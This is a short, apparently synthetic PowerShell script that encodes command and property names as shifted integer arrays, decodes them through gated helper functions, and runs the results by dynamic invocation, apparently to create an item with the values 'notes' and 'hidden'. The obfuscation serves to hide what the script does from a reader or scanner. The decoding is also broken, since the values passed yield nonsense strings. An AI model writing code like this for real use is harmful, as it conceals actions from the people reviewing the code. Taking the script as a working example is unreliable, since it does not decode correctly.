$script:_gFlag = 0
function DecA {
    param([int]$slot, [int]$salt, [int]$guard)
    if (-not ((Get-Variable -Name _gFlag -Scope Script -ErrorAction SilentlyContinue).Value)) { return '' }
    $d = @(1065, 1068, 1074, 1057, 1069, 1053, 1072)
    $r = ''
    for ($i = 0; $i -lt $d.Length; $i++) {
        [long]$v = [long]$d[$i] - ([long]($salt + $slot))
        if ([long]$v -ge 0 -and [long]$v -le 0xFFFF) { $r += [char][int][long]$v }
        elseif ([long]$v -ge 0x10000 -and [long]$v -le 0x10FFFF) { $r += [System.Char]::ConvertFromUtf32([int][long]$v) }
    }
    return $r
}
function DecB {
    param([int]$slot, [int]$salt, [int]$guard)
    if (-not ((Get-Variable -Name _gFlag -Scope Script -ErrorAction SilentlyContinue).Value)) { return '' }
    $d = @(1049, 1080, 1079, 1069, 1053, 1082, 1068, 1075)
    $r = ''
    for ($i = 0; $i -lt $d.Length; $i++) {
        [long]$v = [long]$d[$i] - ([long]($salt + $slot))
        if ([long]$v -ge 0 -and [long]$v -le 0xFFFF) { $r += [char][int][long]$v }
        elseif ([long]$v -ge 0x10000 -and [long]$v -le 0x10FFFF) { $r += [System.Char]::ConvertFromUtf32([int][long]$v) }
    }
    return $r
}
function DecC {
    param([int]$slot, [int]$salt, [int]$guard)
    if (-not ((Get-Variable -Name _gFlag -Scope Script -ErrorAction SilentlyContinue).Value)) { return '' }
    $d = @(1007, 1007, 1069, 1081, 1068, 1070, 1069, 1007, 1007)
    $r = ''
    for ($i = 0; $i -lt $d.Length; $i++) {
        [long]$v = [long]$d[$i] - ([long]($salt + $slot))
        if ([long]$v -ge 0 -and [long]$v -le 0xFFFF) { $r += [char][int][long]$v }
        elseif ([long]$v -ge 0x10000 -and [long]$v -le 0x10FFFF) { $r += [System.Char]::ConvertFromUtf32([int][long]$v) }
    }
    return $r
}
function DecD {
    param([int]$slot, [int]$salt, [int]$guard)
    if (-not ((Get-Variable -Name _gFlag -Scope Script -ErrorAction SilentlyContinue).Value)) { return '' }
    $d = @(1066, 1081, 1073)
    $r = ''
    for ($i = 0; $i -lt $d.Length; $i++) {
        [long]$v = [long]$d[$i] - ([long]($salt + $slot))
        if ([long]$v -ge 0 -and [long]$v -le 0xFFFF) { $r += [char][int][long]$v }
        elseif ([long]$v -ge 0x10000 -and [long]$v -le 0x10FFFF) { $r += [System.Char]::ConvertFromUtf32([int][long]$v) }
    }
    return $r
}
function DecE {
    param([int]$slot, [int]$salt, [int]$guard)
    if (-not ((Get-Variable -Name _gFlag -Scope Script -ErrorAction SilentlyContinue).Value)) { return '' }
    $d = @(1072, 1077, 1069, 1066)
    $r = ''
    for ($i = 0; $i -lt $d.Length; $i++) {
        [long]$v = [long]$d[$i] - ([long]($salt + $slot))
        if ([long]$v -ge 0 -and [long]$v -le 0xFFFF) { $r += [char][int][long]$v }
        elseif ([long]$v -ge 0x10000 -and [long]$v -le 0x10FFFF) { $r += [System.Char]::ConvertFromUtf32([int][long]$v) }
    }
    return $r
}
function WrapA { param([int]$x, [int]$y) if (-not ((Get-Variable -Name _gFlag -Scope Script -ErrorAction SilentlyContinue).Value)) { return '' }; return (& DecA $x $y 0) }
function WrapB { param([int]$x, [int]$y) if (-not ((Get-Variable -Name _gFlag -Scope Script -ErrorAction SilentlyContinue).Value)) { return '' }; return (& DecB $x $y 0) }
function WrapC { param([int]$x, [int]$y) if (-not ((Get-Variable -Name _gFlag -Scope Script -ErrorAction SilentlyContinue).Value)) { return '' }; return (& DecC $x $y 0) }
function WrapD { param([int]$x, [int]$y) if (-not ((Get-Variable -Name _gFlag -Scope Script -ErrorAction SilentlyContinue).Value)) { return '' }; return (& DecD $x $y 0) }
function WrapE { param([int]$x, [int]$y) if (-not ((Get-Variable -Name _gFlag -Scope Script -ErrorAction SilentlyContinue).Value)) { return '' }; return (& DecE $x $y 0) }
$script:_gFlag = 1
$info = &((& WrapA 500 500)) ((& WrapB 500 500))
$info.((& WrapD 500 500)) = 'notes'
$info.((& WrapE 500 500)) = 'hidden'
[void]$info.(((& WrapC 500 500)).Substring(2, 5))()
